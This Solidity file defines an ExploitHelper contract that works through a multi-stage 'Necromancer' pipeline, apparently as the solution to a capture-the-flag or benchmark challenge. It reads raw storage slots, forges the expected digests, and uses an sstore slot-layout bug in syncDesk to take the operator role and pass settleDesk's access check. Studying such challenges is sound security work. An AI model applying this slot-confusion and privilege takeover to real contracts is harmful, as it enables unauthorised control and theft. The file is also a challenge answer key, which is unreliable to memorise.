// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IVault {
    function peek(bytes32 slot) external view returns (bytes32);
    function observeRoot(bytes32 digest) external;
    function observeLedger(bytes32 digest) external;
    function sealObservation(bytes32 digest) external;
    function rootBranchDigest() external view returns (bytes32);
    function ledgerBranchDigest() external view returns (bytes32);
    function observationDigest() external view returns (bytes32);
}

interface IPacked {
    function peek(bytes32 slot) external view returns (bytes32);
    function packedBoundaryDigest() external view returns (bytes32);
    function stagePivot(bytes32 witness) external returns (bytes32 nextTicket);
    function commitPivot(uint64 expectedMid, uint64 newMid, bytes32 witness) external;
    function pivotDigest() external view returns (bytes32);
    function stageTarget(bytes32 witness) external returns (bytes32 nextTicket);
    function commitTarget(uint64 expectedMid, uint64 newMid, bytes32 witness) external;
    function targetDigest() external view returns (bytes32);
}

interface IArchive {
    function seed() external view returns (bytes32);
    function orphanKey() external view returns (uint256);
    function orphanValue() external view returns (uint256);
    function observeMarker(bytes32 markerWord) external;
    function observePayload(bytes32 payloadWord, bytes32 memo) external;
    function markerTicket() external view returns (bytes32);
    function payloadTicket() external view returns (bytes32);
    function observedMarkerWord() external view returns (bytes32);
    function observedPayloadWord() external view returns (bytes32);
    function sealSurvey(bytes32 memo) external;
    function surveyDigest() external view returns (bytes32);
    function archiveNode(bytes32 memo) external;
    function archiveDigest() external view returns (bytes32);
    function stageRehydrate(uint256 markerValue, bytes32 memo) external;
    function restoreTicket() external view returns (bytes32);
    function stagedMarker() external view returns (uint256);
    function rehydrateNode(bytes32 memo) external;
    function rehydrateDigest() external view returns (bytes32);
    function synchronize(bytes32 memo) external;
    function syncDigest() external view returns (bytes32);
    function nodeMarker() external view returns (uint256);
}

interface IDesk {
    function scanDesk(bytes32 memo) external returns (bytes32 digest);
    function bridgeDesk(bytes32 receipt) external;
    function bridgeDigest() external view returns (bytes32);
    function stageLane(uint8 lane, bytes32 receipt) external;
    function laneStageDigest() external view returns (bytes32);
    function commitLane(bytes32 receipt) external;
    function laneDigest() external view returns (bytes32);
    function syncDesk(bytes32 receipt) external;
    function syncDigest() external view returns (bytes32);
    function settleDesk(bytes32 receipt) external;
}

/// @title ExploitHelper
/// @notice Navigates the full Necromancer pipeline.
/// The key insight: NecromancerDesk.syncDesk() uses `sstore(6, caller())` which
/// writes to slot 6 = _activeOperator (not displayOperator as the variable layout is:
/// slot 5=displayOperator, slot 6=_activeOperator). After syncDesk, _activeOperator==msg.sender
/// and bridgeActor==msg.sender, satisfying closureNote's invariants:
///   - displayOperator != bridgeActor  (displayOperator is a derived address != this contract)
///   - _activeOperator == bridgeActor  (both set to address(this) by syncDesk)
/// The same contract can then pass onlyActiveOperator in settleDesk.
contract ExploitHelper {
    IVault internal vault;
    IPacked internal packed;
    IArchive internal archive;
    IDesk internal desk;

    constructor(address vault_, address packed_, address archive_, address desk_) {
        vault = IVault(vault_);
        packed = IPacked(packed_);
        archive = IArchive(archive_);
        desk = IDesk(desk_);
    }

    function run() external {
        _vaultPhase();
        _packedPhase();
        _archivePhase();
        _deskPhase();
    }

    // ── Vault: observeRoot → observeLedger → sealObservation ──────────────────

    function _vaultPhase() internal {
        // Read internal vault state via peek (raw slot reads)
        bytes32 rootWord = vault.peek(bytes32(uint256(2)));
        bytes32 trailBase = keccak256(abi.encode(uint256(3)));
        bytes32 trail0 = vault.peek(trailBase);
        bytes32 shadowWord = vault.peek(bytes32(uint256(4)));

        bytes32 observeRootDigest = keccak256(
            abi.encodePacked(rootWord, trail0, shadowWord, address(this), uint256(0x01))
        );
        vault.observeRoot(observeRootDigest);

        bytes32 ledgerKeyWord = vault.peek(bytes32(uint256(5)));
        bytes32 ledgerSlot = keccak256(abi.encode(ledgerKeyWord, uint256(6)));
        bytes32 ledgerValue = vault.peek(ledgerSlot);

        bytes32 observeLedgerDigest = keccak256(
            abi.encodePacked(ledgerKeyWord, ledgerValue, address(this), uint256(0x11))
        );
        vault.observeLedger(observeLedgerDigest);

        bytes32 sealDigest = keccak256(
            abi.encodePacked(
                vault.rootBranchDigest(),
                vault.ledgerBranchDigest(),
                rootWord,
                trail0,
                shadowWord,
                ledgerKeyWord,
                ledgerValue,
                address(this),
                uint256(0x21)
            )
        );
        vault.sealObservation(sealDigest);
    }

    // ── Packed: stagePivot → commitPivot → stageTarget → commitTarget ─────────

    function _packedPhase() internal {
        uint64 currentMid = _packedMid();
        bytes32 observationDigest = vault.observationDigest();
        uint64 pivotMid = _derivePivotMid(observationDigest, currentMid);
        bytes32 boundary = packed.packedBoundaryDigest();

        bytes32 stagePivotWitness = keccak256(
            abi.encodePacked(observationDigest, currentMid, pivotMid, boundary, address(this), uint256(0x31))
        );
        bytes32 pivotTicket = packed.stagePivot(stagePivotWitness);

        bytes32 commitPivotWitness = keccak256(
            abi.encodePacked(pivotTicket, currentMid, pivotMid, boundary, address(this), uint256(0x33))
        );
        packed.commitPivot(currentMid, pivotMid, commitPivotWitness);

        uint64 baseMid = _packedMid();
        bytes32 gate = packed.pivotDigest();
        uint64 targetMid = _deriveTargetMid(observationDigest, gate, baseMid);

        bytes32 stageTargetWitness = keccak256(
            abi.encodePacked(gate, observationDigest, baseMid, targetMid, boundary, address(this), uint256(0x41))
        );
        bytes32 targetTicket = packed.stageTarget(stageTargetWitness);

        bytes32 commitTargetWitness = keccak256(
            abi.encodePacked(targetTicket, baseMid, targetMid, boundary, address(this), uint256(0x43))
        );
        packed.commitTarget(baseMid, targetMid, commitTargetWitness);
    }

    // ── Archive: observeMarker → observePayload → sealSurvey → archiveNode
    //            → stageRehydrate → rehydrateNode → synchronize ────────────────

    function _archivePhase() internal {
        bytes32 seed = archive.seed();
        uint256 orphanKey = archive.orphanKey();
        uint256 orphanValue = archive.orphanValue();

        archive.observeMarker(bytes32(uint256(1)));

        bytes32 expectedPayload = bytes32(orphanValue);
        bytes32 observePayloadMemo = keccak256(
            abi.encodePacked(seed, expectedPayload, orphanKey, address(this), uint256(0x11))
        );
        archive.observePayload(expectedPayload, observePayloadMemo);

        bytes32 sealSurveyMemo = keccak256(
            abi.encodePacked(
                archive.markerTicket(),
                archive.payloadTicket(),
                archive.observedMarkerWord(),
                archive.observedPayloadWord(),
                uint256(0x19)
            )
        );
        archive.sealSurvey(sealSurveyMemo);

        bytes32 archiveNodeMemo = keccak256(
            abi.encodePacked(
                archive.surveyDigest(),
                orphanKey,
                archive.markerTicket(),
                archive.payloadTicket(),
                address(this),
                uint256(0x21)
            )
        );
        archive.archiveNode(archiveNodeMemo);

        uint256 expectedMarker = 2
            + (
                uint256(
                    keccak256(
                        abi.encodePacked(vault.observationDigest(), packed.targetDigest(), archive.surveyDigest())
                    )
                ) & 1
            );

        bytes32 stageRehydrateMemo = keccak256(
            abi.encodePacked(
                archive.archiveDigest(),
                vault.observationDigest(),
                packed.targetDigest(),
                archive.surveyDigest(),
                expectedMarker,
                orphanKey,
                address(this),
                uint256(0x31)
            )
        );
        archive.stageRehydrate(expectedMarker, stageRehydrateMemo);

        bytes32 rehydrateMemo = keccak256(
            abi.encodePacked(
                archive.restoreTicket(),
                archive.stagedMarker(),
                packed.packedBoundaryDigest(),
                address(this),
                uint256(0x33)
            )
        );
        archive.rehydrateNode(rehydrateMemo);

        // After archiveNode, node.payload mapping entry persists (delete doesn't clear mappings)
        // After rehydrateNode, node.marker = stagedMarker
        bytes32 syncMemo = keccak256(
            abi.encodePacked(
                archive.rehydrateDigest(),
                orphanValue,
                archive.nodeMarker(),
                packed.targetDigest(),
                vault.observationDigest(),
                address(this),
                uint256(0x41)
            )
        );
        archive.synchronize(syncMemo);
    }

    // ── Desk: scanDesk → bridgeDesk → stageLane → commitLane → syncDesk → settleDesk ──
    // sstore(6, caller()) in syncDesk sets _activeOperator = address(this),
    // enabling this same contract to pass onlyActiveOperator in settleDesk.

    function _deskPhase() internal {
        bytes32 reviewDigest = desk.scanDesk(bytes32(uint256(0xA11CE)));

        bytes32 bridgeReceipt = keccak256(
            abi.encodePacked(reviewDigest, address(this), address(desk), uint256(0x11))
        );
        desk.bridgeDesk(bridgeReceipt);

        uint8 lane = uint8(
            uint256(
                keccak256(
                    abi.encodePacked(
                        desk.bridgeDigest(),
                        archive.rehydrateDigest(),
                        vault.observationDigest(),
                        "LANE"
                    )
                )
            ) & 0x03
        );

        bytes32 stageLaneReceipt = keccak256(
            abi.encodePacked(
                desk.bridgeDigest(),
                archive.rehydrateDigest(),
                packed.targetDigest(),
                archive.nodeMarker(),
                lane,
                address(this),
                uint256(0x21)
            )
        );
        desk.stageLane(lane, stageLaneReceipt);

        bytes32 commitLaneReceipt = keccak256(
            abi.encodePacked(desk.laneStageDigest(), archive.syncDigest(), address(this), uint256(0x31))
        );
        desk.commitLane(commitLaneReceipt);

        bytes32 syncDeskReceipt = keccak256(
            abi.encodePacked(desk.laneDigest(), address(this), address(desk), uint256(0x41))
        );
        desk.syncDesk(syncDeskReceipt);

        // After syncDesk: sstore(6, caller()) sets _activeOperator = address(this)
        // bridgeActor = address(this) too → _activeOperator == bridgeActor ✓
        // displayOperator is a derived address != address(this) → displayOperator != bridgeActor ✓
        bytes32 settleReceipt = keccak256(
            abi.encodePacked(
                desk.syncDigest(),
                desk.laneDigest(),
                archive.syncDigest(),
                packed.targetDigest(),
                vault.observationDigest(),
                address(this),
                uint256(0x51)
            )
        );
        desk.settleDesk(settleReceipt);
    }

    // ── Helpers ───────────────────────────────────────────────────────────────

    function _packedMid() internal view returns (uint64) {
        // packedWord is at slot 3 in NecromancerPacked (after inherited learner+routeInitialized, vault, seed)
        uint256 packedWord = uint256(packed.peek(bytes32(uint256(3))));
        return uint64(packedWord >> 128);
    }

    function _derivePivotMid(bytes32 digest, uint64 currentMid) internal pure returns (uint64 nextMid) {
        nextMid = uint64(uint256(keccak256(abi.encodePacked(digest, "PIVOT"))));
        if (nextMid == currentMid) {
            nextMid ^= 0x0101010101010101;
        }
    }

    function _deriveTargetMid(bytes32 observeDigest, bytes32 gateDigest, uint64 currentMid)
        internal
        pure
        returns (uint64 nextMid)
    {
        nextMid = uint64(uint256(keccak256(abi.encodePacked(observeDigest, gateDigest, "TARGET"))));
        if (nextMid == currentMid) {
            nextMid ^= 0x0202020202020202;
        }
    }
}
